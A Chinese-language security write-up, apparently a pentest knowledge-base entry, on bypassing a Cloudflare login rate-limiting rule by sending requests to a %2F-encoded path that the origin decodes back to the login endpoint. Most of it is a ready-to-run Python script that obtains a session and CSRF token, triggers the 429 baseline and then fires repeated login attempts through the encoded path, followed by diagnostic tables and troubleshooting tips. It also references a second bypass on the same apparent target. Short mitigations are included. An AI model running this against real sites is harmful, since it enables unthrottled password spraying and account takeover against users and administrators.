# Cloudflare 速率规则「字面路径」匹配 + %2F 编码绕过（登录限速失效）

## 0. 适用面与结论
- 目标前置 Cloudflare，某个敏感动作（登录、OTP、找回密码、优惠券核销…）的**唯一**节流是
  CF 速率限制规则（rate limiting rule）。
- 源站框架对请求路径做百分号解码后再路由（Sails/Express、Spring MVC、PHP-FPM/FastCGI 等普遍如此）。
- 拦截特征：`429` + `Retry-After: 86400` + 品牌化 "Request blocked" 页面（体积上千字节，
  **不带**应用自己的错误头）。应用的业务拒绝通常是 `401` + 小体积纯文本 + 自己的标记头
  （本例 `x-exit: badCombo`）。用「有没有 x-exit / body 体积」就能区分边缘拦截和源站响应。
- 关键结论：CF 规则匹配的是 URL 的**字面**串。`/api/v1/entrance%2Flogin` 在边缘 ≠
  `/api/v1/entrance/login`，不进入计数；到源站解码后仍是原路径，业务 handler 照常执行。
- 与之相对，`//api/v1/...`、`/API/v1/...`（大小写）、`/api/v1/.../`（尾斜杠）都会被规则正常命中并 429
  —— 说明规则是精确字面匹配，不是前缀/归一化匹配。这一点是判定「%2F 是绕过而非目标没规则」的核心对照。

## 1. 前置
- 无需账号：Sails 站点 `GET /login/`（**必须带尾斜杠**，精确 `/login` 会被 CF managed challenge 403）
  即下发 `Set-Cookie: sails.sid=...`，页面内含 `_csrf: unescape('...')`。
- 浏览器类 UA；串行 0.4~0.5s 间隔稳定复现，≥3s 慢速通常落在速率窗口外不触发。
- 执行机有系统/记录代理时**必须**直连（curl `--noproxy '*'`，requests `trust_env=False`），
  否则看到的是边缘或代理页，全是假阴性/假阳性。
- 出口 IP 用同一连接的 `GET /cdn-cgi/trace` 读取，前后各读一次确认未漂移。

## 2. 一键脚本

```python
#!/usr/bin/env python3
# Cloudflare 速率规则「字面路径」匹配 + %2F 编码绕过（以 Sails 登录器为例）
# 用法: python3 cf_rate_rule_pct2f_bypass.py https://<host> <probe@mail> <wrongpass>
import http.client, json, re, sys, time, urllib.parse

BASE  = sys.argv[1] if len(sys.argv) > 1 else "https://target.example"
EMAIL = sys.argv[2] if len(sys.argv) > 2 else "probe@example.com"
PASS  = sys.argv[3] if len(sys.argv) > 3 else "WrongPass!1"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
u = urllib.parse.urlsplit(BASE)
CONN = http.client.HTTPSConnection(u.hostname, 443, timeout=20)
HOST = u.hostname

def req(method, path, body=None, headers=None):
    h = {"User-Agent": UA, "Host": HOST}
    h.update(headers or {})
    data = json.dumps(body) if body is not None else None
    if data:
        h["Content-Type"] = "application/json"
    CONN.request(method, path, body=data, headers=h)
    r = CONN.getresponse()
    rb = r.read()
    return r.status, {k.lower(): v for k, v in r.getheaders()}, rb

# 0) 同一连接上的出口 IP（前后各看一次，一致才算同一出口）
for _ in range(2):
    _, _, b = req("GET", "/cdn-cgi/trace")
    print("[egress]", [l for l in b.decode(errors="ignore").splitlines()
                       if l.startswith("ip=")])

# 1) 匿名会话 + CSRF（尾斜杠！）
st, hd, b = req("GET", "/login/")
sid  = re.search(r"sails\.sid=[^;]+", hd.get("set-cookie", ""))
csrf = re.search(r"_csrf\s*:\s*unescape\('([^']+)'\)", b.decode(errors="ignore"))
assert sid and csrf, (st, "拿不到会话/CSRF：检查尾斜杠、UA、代理")
csrf = urllib.parse.unquote(csrf.group(1))
print("[session]", st, sid.group(0)[:24], "csrf", csrf[:8] + "...")

H    = {"Cookie": sid.group(0), "x-csrf-token": csrf,
        "Origin": BASE, "Referer": BASE + "/login/"}
BODY = {"_csrf": csrf, "emailAddress": EMAIL, "password": PASS}

def shot(path, tag):
    st, hd, b = req("PUT", path, BODY, H)
    print(f"[{tag}] {st} {len(b)}B retry-after={hd.get('retry-after')} "
          f"x-exit={hd.get('x-exit')} cf-ray={hd.get('cf-ray')}")
    return st

# 2) 基线：字面路径 0.4s 连发 → 期望数发后 429 / Retry-After: 86400 / 大体积品牌页
for i in range(6):
    shot("/api/v1/entrance/login", f"literal-{i+1}")
    time.sleep(0.4)

time.sleep(75)   # 等速率窗口（被 24h 封锁时变体依旧不被计数；等待时长可调）

# 3) 绕过：同一 IP、同一 sid/csrf，路径换 %2F → 期望 6/6 401 + x-exit: badCombo、零 429
ok = 0
for i in range(6):
    ok += shot("/api/v1/entrance%2Flogin", f"pct2f-{i+1}") == 401
    time.sleep(0.5)

# 4) 负向对照：这些变体应重新被规则命中（429），证明匹配是字面精确的
for p in ("//api/v1/entrance/login", "/API/v1/entrance/login", "/api/v1/entrance/login/"):
    shot(p, "control")

print("[verdict]", "BYPASS CONFIRMED" if ok == 6 else f"only {ok}/6 401")
```

## 3. 判据汇总
| 观察 | 判定 |
|---|---|
| 字面路径数发后 `429` + `Retry-After: 86400` + 大体积 HTML、无 `x-exit` | 边缘速率规则命中（存在节流） |
| 同 IP/同会话，`%2F` 变体连续 N≥6 次全 `401` + `x-exit: badCombo`、零 429 | 规则未计数、请求已到源站 → 绕过成立 |
| `//`、`/API/`、尾斜杠变体仍 429 | 规则确为字面精确匹配（排除「本来就没规则」） |
| `%2F` 变体也 429 | 目标已做路径归一/规则改用正则或参数匹配，本手法不适用 |

## 4. 常见假阴性 / 失败原因
- 走了系统代理或记录代理 → 只看到边缘 403/429 或代理页；必须 `--noproxy '*'` / `trust_env=False`。
- `GET /login` 少写尾斜杠 → CF 403 challenge，被误判「拿不到会话」。
- 漏 `x-csrf-token` / `_csrf` → 403，被误判「接口不通」。
- 请求间隔 >3s → 基线触发不出 429，误判「没有限速」。
- 用 GET 或错 method → 405/404，与限速无关。
- 只发 1~2 发就下结论：CF 速率规则常是「窗口内 N 次」阈值，需连发到触发为止。

## 5. 影响与缓解
- 影响：登录口令强度/凭据复用/OTP 猜测在该路径上等于无限制在线尝试；
  若该动作是唯一防线，可对任意账号（含管理员）做高速喷洒。
- 缓解：规则改用 URI 参数化或包含解码后路径的正则；源站侧加按 (账号, 源 IP) 的计数；
  对 %2F / %252F / 重复斜杠做解码后归一；HTTP 与 socket.io/RPC 等旁路通道共用同一计数器。

## 6. 关联
- 同目标另一条独立绕过面（会话键 + socket.io RPC 通道）：
  `kb:nonkyc-sails-socketio-rpc-login-ratelimit-bypass`（id 30782），两者可叠加。